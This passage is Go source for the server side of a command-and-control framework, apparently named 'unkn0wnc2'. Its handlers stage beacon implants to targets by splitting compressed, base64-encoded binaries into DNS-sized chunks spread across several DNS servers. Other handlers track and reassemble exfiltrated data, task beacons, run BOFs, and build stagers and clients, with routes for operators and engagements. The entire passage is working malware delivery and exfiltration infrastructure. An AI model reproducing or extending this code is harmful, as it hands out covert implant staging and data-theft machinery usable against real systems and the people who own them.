		fmt.Printf("[API] Error querying client binaries from database: %v\n", err)
		api.sendError(w, http.StatusInternalServerError, "failed to retrieve client binaries")
		return
	}

	fmt.Printf("[API] Returning %d client binaries from database\n", len(binaries))

	if len(binaries) == 0 {
		binaries = []ClientBinary{}
	}

	api.sendJSON(w, binaries)
}

// handleListStagerSessions returns all stager deployment sessions
func (api *APIServer) handleListStagerSessions(w http.ResponseWriter, r *http.Request) {
	sessions, err := api.db.GetStagerSessions(100) // Last 100 sessions
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to retrieve stager sessions")
		return
	}
	// A nil slice marshals to JSON null; every client then has to special-case it,
	// and this page previously crashed doing `data.success` on null.
	if sessions == nil {
		sessions = []StagerSession{}
	}

	api.sendJSON(w, sessions)
}

// handleGetStagerSession returns details of a specific stager session
func (api *APIServer) handleGetStagerSession(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	sessionID := vars["id"]

	session, err := api.db.GetStagerSession(sessionID)
	if err != nil {
		api.sendError(w, http.StatusNotFound, "stager session not found")
		return
	}

	api.sendJSON(w, session)
}

// handleDeleteStagerSession deletes a stager session
func (api *APIServer) handleDeleteStagerSession(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	sessionID := vars["id"]

	err := api.db.DeleteStagerSession(sessionID)
	if err != nil {
		api.sendError(w, http.StatusNotFound, err.Error())
		return
	}

	api.sendSuccess(w, "stager session deleted", nil)
}

// handleUpdateStagerSessionStatus updates a stager session status (e.g., mark as failed)
func (api *APIServer) handleUpdateStagerSessionStatus(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	sessionID := vars["id"]

	var req struct {
		Status string `json:"status"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	err := api.db.UpdateStagerSessionStatus(sessionID, req.Status == "failed")
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, err.Error())
		return
	}

	api.sendSuccess(w, "stager session status updated", nil)
}

// handleDeleteExfilTransfer deletes an exfil transfer and associated data
func (api *APIServer) handleDeleteExfilTransfer(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	sessionID := vars["id"]

	err := api.db.DeleteExfilTransfer(sessionID)
	if err != nil {
		api.sendError(w, http.StatusNotFound, err.Error())
		return
	}

	api.sendSuccess(w, "exfil transfer deleted", nil)
}

// handleUpdateExfilTransferStatus updates an exfil transfer status
func (api *APIServer) handleUpdateExfilTransferStatus(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	sessionID := vars["id"]

	var req struct {
		Status string `json:"status"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	if req.Status != "failed" && req.Status != "complete" && req.Status != "receiving" {
		api.sendError(w, http.StatusBadRequest, "invalid status (must be: failed, complete, receiving)")
		return
	}

	err := api.db.UpdateExfilTransferStatus(sessionID, req.Status)
	if err != nil {
		api.sendError(w, http.StatusNotFound, err.Error())
		return
	}

	BroadcastExfilUpdate(map[string]interface{}{
		"session_id": sessionID,
		"status":     req.Status,
	})

	// When marking failed, push any beacons stuck in "exfiltrating" back to active
	if req.Status == "failed" {
		stuckBeacons, _ := api.db.GetBeaconIDsByStatus("exfiltrating")
		for _, bid := range stuckBeacons {
			if err := api.db.UpdateBeaconStatus(bid, "active"); err == nil {
				BroadcastBeaconUpdate(map[string]interface{}{
					"id":     bid,
					"status": "active",
				})
			}
		}
	}

	api.sendSuccess(w, "exfil transfer status updated", nil)
}

// handleUpdateTaskStatus updates a task status
func (api *APIServer) handleUpdateTaskStatus(w http.ResponseWriter, r *http.Request) {
	vars := mux.Vars(r)
	taskID := vars["id"]

	var req struct {
		Status string `json:"status"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	if req.Status != "failed" && req.Status != "completed" && req.Status != "pending" {
		api.sendError(w, http.StatusBadRequest, "invalid status (must be: failed, completed, pending)")
		return
	}

	err := api.db.UpdateTaskStatus(taskID, req.Status)
	if err != nil {
		api.sendError(w, http.StatusNotFound, err.Error())
		return
	}

	api.sendSuccess(w, "task status updated", nil)
}

// Stager Protocol Handlers (called by DNS servers)

// StagerInitRequest represents a stager initialization request from DNS server
type StagerInitRequest struct {
	StagerIP    string `json:"stager_ip"`
	OS          string `json:"os"`
	Arch        string `json:"arch"`
	DNSServerID string `json:"dns_server_id"`
}

// StagerInitResponse contains session info and chunk assignments
type StagerInitResponse struct {
	SessionID      string   `json:"session_id"`
	TotalChunks    int      `json:"total_chunks"`
	DNSDomains     []string `json:"dns_domains"`
	ChunkSize      int      `json:"chunk_size"`
	SHA256Checksum string   `json:"sha256_checksum"` // Hex-encoded SHA256 of original binary for verification
}

// loadAndProcessClientBinary loads a client binary from disk and processes it for stager deployment
// Automatically finds the most recent beacon for the given OS/Arch from builds directory
// Returns: clientBinaryID, base64Data, totalChunks, sha256Checksum, error
func (api *APIServer) loadAndProcessClientBinary(osType, arch string) (string, string, int, string, error) {
	// Derive builds directory from database path (/opt/unkn0wnc2/master.db -> /opt/unkn0wnc2/builds/client)
	dbDir := filepath.Dir(api.config.DatabasePath)
	buildsDir := filepath.Join(dbDir, "builds", "client")

	// Determine what we're looking for
	var clientFilename string
	if strings.ToLower(osType) == "windows" {
		clientFilename = "beacon-windows"
	} else {
		clientFilename = "beacon-linux"
	}

	// Find all matching beacon files (exclude .meta.json files)
	allFiles, err := filepath.Glob(filepath.Join(buildsDir, clientFilename+"-*"))
	if err != nil {
		return "", "", 0, "", fmt.Errorf("failed to search builds directory: %w", err)
	}

	// Filter out .meta.json files to get only actual binaries
	var files []string
	for _, f := range allFiles {
		if !strings.HasSuffix(f, ".meta.json") {
			files = append(files, f)
		}
	}

	if len(files) == 0 {
		return "", "", 0, "", fmt.Errorf("no beacon found for %s/%s in %s", osType, arch, buildsDir)
	}

	// Sort files to ensure consistent ordering (most recent last by timestamp in filename)
	sort.Strings(files)

	// Use the most recent file (last in sorted list)
	clientPath := files[len(files)-1]
	beaconID := filepath.Base(clientPath)

	fmt.Printf("[Archon] Loading client binary: %s\n", clientPath)

	// Read client binary
	clientData, err := os.ReadFile(clientPath)
	if err != nil {
		return "", "", 0, "", fmt.Errorf("failed to read client binary: %w", err)
	}

	fmt.Printf("[Archon] Loaded client binary: %d bytes\n", len(clientData))

	// Calculate SHA256 checksum of original binary for verification
	checksumBytes := sha256.Sum256(clientData)
	checksum := hex.EncodeToString(checksumBytes[:])
	fmt.Printf("[Archon] SHA256 checksum: %s\n", checksum)

	// Compress with gzip
	var compressedBuf bytes.Buffer
	gzWriter := gzip.NewWriter(&compressedBuf)
	_, err = gzWriter.Write(clientData)
	if err != nil {
		return "", "", 0, "", fmt.Errorf("failed to compress client: %w", err)
	}
	gzWriter.Close()

	compressed := compressedBuf.Bytes()
	fmt.Printf("[Archon] Compressed: %d bytes -> %d bytes (%.1f%% reduction)\n",
		len(clientData), len(compressed),
		100.0*(1.0-float64(len(compressed))/float64(len(clientData))))

	// Base64 encode
	base64Data := base64.StdEncoding.EncodeToString(compressed)
	fmt.Printf("[Archon] Base64 encoded: %d bytes\n", len(base64Data))

	// Calculate total chunks
	// DNS UDP limit: 512 bytes - headers (~125 bytes) - "CHUNK|" (6 bytes) - TXT overhead (~10 bytes) = ~370 bytes safe
	const chunkSize = 370
	totalChunks := (len(base64Data) + chunkSize - 1) / chunkSize

	fmt.Printf("[Archon] Will split into %d chunks of %d bytes each\n", totalChunks, chunkSize)

	// Get active DNS domains for the client_binaries record
	dnsServers, err := api.db.GetDNSServers()
	var dnsDomains []string
	if err == nil {
		for _, server := range dnsServers {
			if server.Status == "active" && server.Domain != "" {
				dnsDomains = append(dnsDomains, server.Domain)
			}
		}
	}
	dnsDomainsStr := strings.Join(dnsDomains, ",")

	// Ensure this beacon exists in client_binaries table (needed for foreign key constraint)
	err = api.db.UpsertClientBinary(beaconID, filepath.Base(clientPath), osType, arch,
		len(clientData), len(compressed), len(base64Data), totalChunks, base64Data, dnsDomainsStr, checksum)
	if err != nil {
		return "", "", 0, "", fmt.Errorf("failed to register client binary in database: %w", err)
	}

	return beaconID, base64Data, totalChunks, checksum, nil
} // handleStagerInit processes stager initialization (STG message forwarded from DNS server)
func (api *APIServer) handleStagerInit(w http.ResponseWriter, r *http.Request) {
	var req StagerInitRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	dnsServerID := r.Header.Get("X-DNS-Server-ID")
	if dnsServerID == "" {
		dnsServerID = req.DNSServerID
	}

	if api.config.Debug {
		fmt.Printf("[API] Stager init request: %s (%s/%s) via DNS server %s\n",
			req.StagerIP, req.OS, req.Arch, dnsServerID)
	}

	// Load and process client binary from filesystem
	clientBinaryID, base64Data, totalChunks, sha256Checksum, err := api.loadAndProcessClientBinary(req.OS, req.Arch)
	if err != nil {
		// Always log this error - critical for troubleshooting
		fmt.Printf("[API] Failed to load client binary for %s/%s: %v\n", req.OS, req.Arch, err)
		api.sendError(w, http.StatusNotFound, fmt.Sprintf("failed to load client binary: %v", err))
		return
	}

	// Safe checksum display (handle short checksums)
	checksumDisplay := sha256Checksum
	if len(checksumDisplay) > 16 {
		checksumDisplay = checksumDisplay[:16]
	}
	fmt.Printf("[API] Loaded client binary: %s (%d chunks, checksum: %s)\n", clientBinaryID, totalChunks, checksumDisplay)

	// Create stager session with DETERMINISTIC ID based on stager IP + binary ID
	// This ensures Shadow Mesh works correctly - all DNS servers generate the same session ID
	sessionID := generateDeterministicStagerSessionID(req.StagerIP, clientBinaryID)

	err = api.db.CreateStagerSession(
		sessionID,
		req.StagerIP,
		req.OS,
		req.Arch,
		clientBinaryID,
		dnsServerID,
		totalChunks,
	)

	if err != nil {
		// Always log this error (not just in debug mode) - critical for troubleshooting
		fmt.Printf("[API] Failed to create stager session: %v\n", err)
		api.sendError(w, http.StatusInternalServerError, fmt.Sprintf("failed to create stager session: %v", err))
		return
	}

	// Get active DNS servers for distribution
	dnsServers, err := api.db.GetDNSServers()
	if err != nil || len(dnsServers) == 0 {
		api.sendError(w, http.StatusInternalServerError, "no DNS servers available")
		return
	}

	// Extract DNS server IDs and domains
	var dnsServerIDs []string
	var dnsDomains []string
	for _, server := range dnsServers {
		if server.Status == "active" {
			dnsServerIDs = append(dnsServerIDs, server.ID)
			dnsDomains = append(dnsDomains, server.Domain)
		}
	}

	if len(dnsServerIDs) == 0 {
		api.sendError(w, http.StatusInternalServerError, "no active DNS servers")
		return
	}

	// Split base64 data into chunks
	// DNS UDP limit: 512 bytes - headers (~125 bytes) - "CHUNK|" (6 bytes) - TXT overhead (~10 bytes) = ~370 bytes safe
	const chunkSize = 370
	var chunks []string
	for i := 0; i < len(base64Data); i += chunkSize {
		end := i + chunkSize
		if end > len(base64Data) {
			end = len(base64Data)
		}
		chunks = append(chunks, base64Data[i:end])
	}

	// Assign chunks to DNS servers (round-robin)
	err = api.db.AssignStagerChunks(sessionID, clientBinaryID, chunks, dnsServerIDs)
	if err != nil {
		api.sendError(w, http.StatusInternalServerError, "failed to assign chunks")
		if api.config.Debug {
			fmt.Printf("[API] Failed to assign chunks: %v\n", err)
		}
		return
	}

	// Always log stager session creation (not just in debug mode)
	fmt.Printf("[API] Stager session created: %s | Stager: %s (%s/%s) | Chunks: %d across %d DNS servers\n",
		sessionID, req.StagerIP, req.OS, req.Arch, totalChunks, len(dnsServerIDs))

	if api.config.Debug {
		fmt.Printf("[API] DNS domains available: %v\n", dnsDomains)
	}

	// Return simple session info (domains are compiled into stager now)
	response := StagerInitResponse{
		SessionID:      sessionID,
		TotalChunks:    totalChunks,
		DNSDomains:     nil,            // Not needed - stager has domains compiled in
		ChunkSize:      370,            // DNS-safe chunk size
		SHA256Checksum: sha256Checksum, // For binary signature verification
	}

	api.sendJSON(w, response)
}

// StagerChunkRequest represents a chunk request from DNS server
type StagerChunkRequest struct {
	SessionID  string `json:"session_id"`
	ChunkIndex int    `json:"chunk_index"`
	StagerIP   string `json:"stager_ip"`
}

// StagerChunkResponse contains chunk data
type StagerChunkResponse struct {
	ChunkIndex int    `json:"chunk_index"`
	ChunkData  string `json:"chunk_data"`
	Success    bool   `json:"success"`
	Message    string `json:"message,omitempty"`
}

// handleStagerChunk processes chunk requests (ACK message forwarded from DNS server)
func (api *APIServer) handleStagerChunk(w http.ResponseWriter, r *http.Request) {
	var req StagerChunkRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	dnsServerID := r.Header.Get("X-DNS-Server-ID")

	// Get chunk from database
	chunkData, assignedDNS, err := api.db.GetStagerChunk(req.SessionID, req.ChunkIndex)
	if err != nil {
		api.sendJSON(w, StagerChunkResponse{
			ChunkIndex: req.ChunkIndex,
			Success:    false,
			Message:    "chunk not found",
		})
		return
	}

	// Mark chunk as delivered
	if err := api.db.MarkStagerChunkDelivered(req.SessionID, req.ChunkIndex); err != nil {
		if api.config.Debug {
			fmt.Printf("[API] Warning: Failed to mark chunk as delivered: %v\n", err)
		}
	}

	// Update session activity
	api.db.UpdateStagerSessionActivity(req.SessionID)

	// Log chunk delivery (always, not just debug)
	fmt.Printf("[API] Chunk %d delivered to stager %s via DNS server %s\n",
		req.ChunkIndex, req.StagerIP, dnsServerID)

	if api.config.Debug {
		fmt.Printf("[API] Debug: Session %s, assigned to %s\n", req.SessionID, assignedDNS)
	}

	// Return chunk data
	response := StagerChunkResponse{
		ChunkIndex: req.ChunkIndex,
		ChunkData:  chunkData,
		Success:    true,
	}

	api.sendJSON(w, response)
}

// StagerContactRequest represents a stager making first contact with DNS server
type StagerContactRequest struct {
	DNSServerID    string `json:"dns_server_id"`
	ApiKey         string `json:"api_key"`
	ClientBinaryID string `json:"client_binary_id"`
	StagerIP       string `json:"stager_ip"`
	OS             string `json:"os"`
	Arch           string `json:"arch"`
	TotalChunks    int    `json:"total_chunks,omitempty"`
}

// StagerProgressRequest represents a progress report from DNS server
type StagerProgressRequest struct {
	DNSServerID string `json:"dns_server_id"`
	SessionID   string `json:"session_id"`
	ChunkIndex  int    `json:"chunk_index"`
	StagerIP    string `json:"stager_ip"`
}

// generateDeterministicStagerSessionID creates a consistent session ID based on stager IP + binary ID
// This ensures all DNS servers generate the same session ID for the same stager deployment
// Critical for Shadow Mesh: stager load-balances across multiple DNS servers
// sha256Hash returns hex-encoded SHA256 hash of input string
func sha256Hash(data string) string {
	hash := sha256.Sum256([]byte(data))
	return hex.EncodeToString(hash[:])
}

func generateDeterministicStagerSessionID(stagerIP, clientBinaryID string) string {
	// Hash stager IP + client binary ID to get deterministic session ID
	data := fmt.Sprintf("%s|%s", stagerIP, clientBinaryID)
	hash := sha256.Sum256([]byte(data))

	// Use first 4 hex chars from hash (16 bits) - matches stg_XXXX format
	hashHex := hex.EncodeToString(hash[:])
	return fmt.Sprintf("stg_%s", hashHex[:4])
}

// handleStagerContact records when a stager makes first contact with a DNS server (from cache)
// This does NOT create a new session - the session was already created when Master built the stager
func (api *APIServer) handleStagerContact(w http.ResponseWriter, r *http.Request) {
	var req StagerContactRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	dnsServerID := r.Header.Get("X-DNS-Server-ID")
	if dnsServerID == "" {
		dnsServerID = req.DNSServerID
	}

	// Create a stager session when contact is made from cache
	// Generate DETERMINISTIC session ID based on stager IP + binary ID
	// This ensures all DNS servers use the same session ID for the same stager
	sessionID := generateDeterministicStagerSessionID(req.StagerIP, req.ClientBinaryID)

	// Get total chunks - use request value first, fallback to database lookup
	chunkCount := req.TotalChunks
	if chunkCount == 0 {
		var err error
		chunkCount, err = api.db.GetCachedChunkCount(req.ClientBinaryID)
		if err != nil {
			fmt.Printf("[API] Warning: Could not get chunk count for cached binary %s: %v\n", req.ClientBinaryID, err)
		}
	}

	// Create stager session in database for UI tracking
	err := api.db.CreateStagerSession(
		sessionID,
		req.StagerIP,
		req.OS,
		req.Arch,
		req.ClientBinaryID,
		dnsServerID,
		chunkCount,
	)

	if err != nil {
		// Log error but don't fail - DNS server already serving from cache
		fmt.Printf("[API] Warning: Failed to create stager session for tracking: %v\n", err)
	} else {
		fmt.Printf("[API] Stager session created from cache contact: %s | Stager: %s (%s/%s) | Binary: %s | Chunks: %d\n",
			sessionID, req.StagerIP, req.OS, req.Arch, req.ClientBinaryID, chunkCount)
	}

	// Log the contact
	fmt.Printf("[API] Stager contact: %s (%s/%s) contacted DNS server %s using cached binary %s\n",
		req.StagerIP, req.OS, req.Arch, dnsServerID, req.ClientBinaryID)

	// Return success with session ID for DNS server to use in progress reports
	api.sendSuccess(w, "contact recorded", map[string]interface{}{
		"session_id": sessionID,
	})
}

// handleStagerProgress processes stager chunk delivery progress reports from DNS servers
func (api *APIServer) handleStagerProgress(w http.ResponseWriter, r *http.Request) {
	var req StagerProgressRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	dnsServerID := r.Header.Get("X-DNS-Server-ID")
	if dnsServerID == "" {
		dnsServerID = req.DNSServerID
	}

	// Mark chunk as delivered in database
	if err := api.db.MarkStagerChunkDelivered(req.SessionID, req.ChunkIndex); err != nil {
		if api.config.Debug {
			fmt.Printf("[API] Warning: Failed to mark chunk %d as delivered: %v\n", req.ChunkIndex, err)
		}
	}

	// Update session activity
	api.db.UpdateStagerSessionActivity(req.SessionID)

	// Log progress (periodic batching could reduce logs)
	if req.ChunkIndex%100 == 0 || api.config.Debug {
		fmt.Printf("[API] Progress: Chunk %d delivered for session %s via DNS %s\n",
			req.ChunkIndex, req.SessionID, dnsServerID)
	}

	api.sendSuccess(w, "progress recorded", nil)
}

// MissingChunksRequest represents chunks being sent by a DNS server to fill gaps
type MissingChunksRequest struct {
	DNSServerID string            `json:"dns_server_id"`
	APIKey      string            `json:"api_key"`
	ID          string            `json:"id"`     // task_id or session_id
	Type        string            `json:"type"`   // "task" or "exfil"
	Chunks      map[string]string `json:"chunks"` // chunk_index -> base64 data
}

// handleMissingChunks receives missing chunks from DNS servers
func (api *APIServer) handleMissingChunks(w http.ResponseWriter, r *http.Request) {
	var req MissingChunksRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		api.sendError(w, http.StatusBadRequest, "invalid request body")
		return
	}

	dnsServerID := r.Header.Get("X-DNS-Server-ID")
	if dnsServerID == "" {
		dnsServerID = req.DNSServerID
	}

	if len(req.Chunks) == 0 {
		api.sendSuccess(w, "no chunks to process", nil)
		return
	}

	// Decode chunks from base64
	chunks := make(map[int][]byte)
	for idxStr, b64Data := range req.Chunks {
		idx, err := strconv.Atoi(idxStr)
		if err != nil {
			fmt.Printf("[API] Warning: Invalid chunk index %q: %v\n", idxStr, err)
			continue
		}
		data, err := base64.StdEncoding.DecodeString(b64Data)
		if err != nil {
			fmt.Printf("[API] Warning: Failed to decode chunk %s: %v\n", idxStr, err)
			continue
		}
		chunks[idx] = data
	}

	if req.Type == "task" {
		if err := api.db.ReceiveMissingChunks(req.ID, chunks, dnsServerID); err != nil {
			fmt.Printf("[API] Error receiving missing chunks for task %s: %v\n", req.ID, err)
			api.sendError(w, http.StatusInternalServerError, "failed to process chunks")
			return
		}
		fmt.Printf("[API] Received %d missing chunks for task %s from DNS %s\n", len(chunks), req.ID, dnsServerID)
	} else if req.Type == "exfil" {
		if err := api.db.ReceiveMissingExfilChunks(req.ID, chunks, dnsServerID); err != nil {
			fmt.Printf("[API] Error receiving missing exfil chunks for session %s: %v\n", req.ID, err)
			api.sendError(w, http.StatusInternalServerError, "failed to process exfil chunks")
			return
		}
		fmt.Printf("[API] Received %d missing exfil chunks for session %s from DNS %s\n", len(chunks), req.ID, dnsServerID)
	} else {
		api.sendError(w, http.StatusBadRequest, fmt.Sprintf("unknown chunk type: %s", req.Type))
		return
	}

	api.sendSuccess(w, "chunks received", map[string]interface{}{
		"received": len(chunks),
	})
}

// panicRecoveryMiddleware catches panics and prevents server crashes
func (api *APIServer) panicRecoveryMiddleware(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		defer func() {
			if err := recover(); err != nil {
				fmt.Printf("[API] PANIC RECOVERED: %v\nPath: %s %s\n", err, r.Method, r.URL.Path)
				// Try to send error response (might fail if headers already sent)
				w.WriteHeader(http.StatusInternalServerError)
				json.NewEncoder(w).Encode(map[string]interface{}{
					"success": false,
					"message": "internal server error",
				})
			}
		}()
		next.ServeHTTP(w, r)
	})
}

// SetupRoutes configures all API routes
func (api *APIServer) SetupRoutes(router *mux.Router) {
	// Add recovery and request-size protection to every route before auth/body parsing.
	router.Use(securityHeadersMiddleware)
	router.Use(api.panicRecoveryMiddleware)
	router.Use(api.requestBodyLimitMiddleware)

	// Web UI endpoints (serve HTML)
	router.HandleFunc("/", api.handleRoot).Methods("GET")
	router.HandleFunc("/login", api.handleLoginPage).Methods("GET")
	router.HandleFunc("/dashboard", api.handleDashboardPage).Methods("GET")
	router.HandleFunc("/beacon", api.handleBeaconPage).Methods("GET")
	router.HandleFunc("/listeners", api.handleListenersPage).Methods("GET")
	router.HandleFunc("/listener", api.handleListenerPage).Methods("GET")
	// Kept as an alias: this route previously served a page file that did not exist.
	router.HandleFunc("/dns-servers", api.handleListenersPage).Methods("GET")
	router.HandleFunc("/builder", api.handleBuilderPage).Methods("GET")
	// HTTP profiles live on the listeners page: a profile only exists to be served
	// by a listener, so they belong in one view. Kept as a redirect for bookmarks.
	router.HandleFunc("/profiles", func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, "/listeners#profiles", http.StatusFound)
	}).Methods("GET")
	router.HandleFunc("/tasks", api.handleTasksPage).Methods("GET")
	router.HandleFunc("/settings", api.handleSettingsPage).Methods("GET")
	router.HandleFunc("/users", api.handleSettingsPage).Methods("GET")
	router.HandleFunc("/exfils", api.handleExfilsPage).Methods("GET")
	router.HandleFunc("/logs", api.handleLogsPage).Methods("GET")
	router.HandleFunc("/report", api.handleReportPage).Methods("GET")

	// Serve static files (CSS, JS, images) - support both /web/static/ and /static/
	staticHandler := http.StripPrefix("/static/", http.FileServer(http.Dir(filepath.Join(api.config.WebRoot, "static"))))
	router.PathPrefix("/static/").Handler(staticHandler)
	router.PathPrefix("/web/static/").Handler(
		http.StripPrefix("/web/static/", http.FileServer(http.Dir(filepath.Join(api.config.WebRoot, "static")))),
	)

	// WebSocket endpoint (auth via cookie)
	router.HandleFunc("/ws", api.handleWebSocket).Methods("GET")

	// Hosted MCP endpoint (Streamable HTTP, stateless). Authenticated by a
	// scoped API token only; enabled and loopback-restricted from Settings -> MCP.
	router.Handle("/mcp", api.rateLimitMiddleware(api.apiLimiter)(api.authMiddleware(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		api.handleMCP(w, r, router)
	}))))

	// Public API endpoints (no auth required) - with strict rate limiting
	authRouter := router.PathPrefix("/api/auth").Subrouter()
	authRouter.Use(api.rateLimitMiddleware(api.authLimiter))
	authRouter.HandleFunc("/login", api.handleLogin).Methods("POST")

	// Operator endpoints (JWT auth required) - with standard rate limiting
	operatorRouter := router.PathPrefix("/api").Subrouter()
	operatorRouter.Use(api.rateLimitMiddleware(api.apiLimiter))
	operatorRouter.Use(api.authMiddleware)
	operatorRouter.Use(api.csrfMiddleware) // CSRF protection for web UI
	operatorRouter.Use(api.engagementObjectScopeMiddleware)
	operatorWrite := requireRoles("admin", "operator")

	operatorRouter.HandleFunc("/auth/logout", api.handleLogout).Methods("POST")
	operatorRouter.HandleFunc("/auth/me", api.handleCurrentUser).Methods("GET")

	// User management endpoints
	operatorRouter.HandleFunc("/operators", api.handleListOperators).Methods("GET")
	operatorRouter.HandleFunc("/operators/{id}", api.handleGetOperator).Methods("GET")
	operatorRouter.HandleFunc("/operators", api.handleCreateOperator).Methods("POST")
	operatorRouter.HandleFunc("/operators/{id}", api.handleUpdateOperator).Methods("PUT")
	operatorRouter.HandleFunc("/operators/{id}/password", api.handleChangePassword).Methods("POST")
	operatorRouter.HandleFunc("/operators/{id}", api.handleDeleteOperator).Methods("DELETE")
	operatorRouter.HandleFunc("/operators/{id}/status", api.handleToggleOperatorStatus).Methods("POST")
	operatorRouter.HandleFunc("/tokens", api.handleListAPITokens).Methods("GET")
	operatorRouter.HandleFunc("/tokens", api.handleCreateAPIToken).Methods("POST")
	operatorRouter.HandleFunc("/tokens/{jti}", api.handleRevokeAPIToken).Methods("DELETE")
	operatorRouter.HandleFunc("/tokens/{jti}/renew", api.handleRenewAPIToken).Methods("POST")
	operatorRouter.HandleFunc("/mcp/status", api.handleMCPStatus).Methods("GET")
	operatorRouter.HandleFunc("/mcp/config", api.handleUpdateMCPConfig).Methods("PUT")

	operatorRouter.Handle("/engagements", operatorWrite(http.HandlerFunc(api.handleListEngagements))).Methods("GET")
	operatorRouter.Handle("/engagements", operatorWrite(http.HandlerFunc(api.handleCreateEngagement))).Methods("POST")
	operatorRouter.Handle("/engagements/{id}", operatorWrite(http.HandlerFunc(api.handleUpdateEngagement))).Methods("PATCH")
	operatorRouter.Handle("/engagements/{id}", operatorWrite(http.HandlerFunc(api.handleDeleteEngagement))).Methods("DELETE")
	operatorRouter.Handle("/engagements/{id}/members", operatorWrite(http.HandlerFunc(api.handleSetEngagementMembers))).Methods("PUT")

	operatorRouter.HandleFunc("/dns-servers", api.handleListDNSServers).Methods("GET")
	operatorRouter.Handle("/dns-servers/{id}", operatorWrite(http.HandlerFunc(api.handleDeleteDNSServer))).Methods("DELETE")
	operatorRouter.HandleFunc("/beacons", api.handleListBeacons).Methods("GET")
	// Registered before /beacons/{id}/task so the literal path wins the match.
	operatorRouter.Handle("/beacons/bulk/task", operatorWrite(http.HandlerFunc(api.handleBulkBeaconTask))).Methods("POST")
	operatorRouter.HandleFunc("/beacons/{id}", api.handleGetBeacon).Methods("GET")
	operatorRouter.HandleFunc("/beacons/{id}/build-config", api.handleGetBeaconBuildConfig).Methods("GET")
	operatorRouter.HandleFunc("/beacons/{id}/dns-contacts", api.handleGetBeaconDNSContacts).Methods("GET")
	operatorRouter.HandleFunc("/beacons/{id}/http-contacts", api.handleGetBeaconHTTPContacts).Methods("GET")
	operatorRouter.HandleFunc("/beacons/{id}/domains", api.handleGetBeaconDomains).Methods("GET")
	operatorRouter.Handle("/beacons/{id}/domains", operatorWrite(http.HandlerFunc(api.handleUpdateBeaconDomain))).Methods("PUT")
	operatorRouter.Handle("/beacons/{id}/domains", operatorWrite(http.HandlerFunc(api.handleAddBeaconDomain))).Methods("POST")
	// BOF execution and per-beacon HTTP listener management (beacon dashboard).
	operatorRouter.Handle("/beacons/{id}/bof", operatorWrite(http.HandlerFunc(api.handleRunBOF))).Methods("POST")
	operatorRouter.HandleFunc("/beacons/{id}/http-listeners", api.handleListBeaconHTTPListeners).Methods("GET")
	operatorRouter.Handle("/beacons/{id}/http-listeners", operatorWrite(http.HandlerFunc(api.handleSetBeaconHTTPListeners))).Methods("POST")
	operatorRouter.Handle("/beacons/{id}", operatorWrite(http.HandlerFunc(api.handleDeleteBeacon))).Methods("DELETE")
	operatorRouter.Handle("/beacons/{id}/task", operatorWrite(http.HandlerFunc(api.handleCreateTask))).Methods("POST")
	operatorRouter.HandleFunc("/tasks", api.handleListTasks).Methods("GET")
	operatorRouter.HandleFunc("/tasks/{id}", api.handleGetTask).Methods("GET")
	operatorRouter.Handle("/tasks/{id}", operatorWrite(http.HandlerFunc(api.handleDeleteTask))).Methods("DELETE")
	operatorRouter.HandleFunc("/tasks/{id}/result", api.handleGetTaskResult).Methods("GET")
	operatorRouter.HandleFunc("/tasks/{id}/progress", api.handleGetTaskProgress).Methods("GET")
	operatorRouter.HandleFunc("/tasks/{id}/status", api.handleGetTaskStatus).Methods("GET")
	operatorRouter.HandleFunc("/stats", api.handleStats).Methods("GET")
	operatorRouter.HandleFunc("/timeline", api.handleTimeline).Methods("GET")
	operatorRouter.HandleFunc("/exfil/transfers", api.handleListExfilTransfers).Methods("GET")
	operatorRouter.HandleFunc("/exfil/transfers/{id}", api.handleGetExfilTransfer).Methods("GET")
	operatorRouter.HandleFunc("/exfil/transfers/{id}/download", api.handleDownloadExfilArtifact).Methods("GET")

	// Builder endpoints
	operatorRouter.Handle("/builder/dns-server", operatorWrite(http.HandlerFunc(api.handleBuildDNSServer))).Methods("POST")
	operatorRouter.Handle("/builder/client", operatorWrite(http.HandlerFunc(api.handleBuildClient))).Methods("POST")
	operatorRouter.HandleFunc("/builder/client-binaries", api.handleListClientBinaries).Methods("GET")
	operatorRouter.HandleFunc("/wraith/configs", api.handleListWraithConfigs).Methods("GET")
	operatorRouter.Handle("/builder/stager", operatorWrite(http.HandlerFunc(api.handleBuildStager))).Methods("POST")
	operatorRouter.HandleFunc("/builder/builds", api.handleListBuilds).Methods("GET")
	operatorRouter.HandleFunc("/builder/builds/download", api.handleDownloadBuild).Methods("GET")
	operatorRouter.Handle("/builder/builds/delete", operatorWrite(http.HandlerFunc(api.handleDeleteBuild))).Methods("DELETE")

	// Malleable HTTP listener profiles
	operatorRouter.HandleFunc("/http/profiles", api.handleListHTTPProfiles).Methods("GET")
	operatorRouter.HandleFunc("/http/profile-template", api.handleHTTPProfileTemplate).Methods("GET")
	operatorRouter.Handle("/http/profiles", operatorWrite(http.HandlerFunc(api.handleSaveHTTPProfile))).Methods("POST")
	operatorRouter.HandleFunc("/http/profiles/{name}", api.handleGetHTTPProfile).Methods("GET")
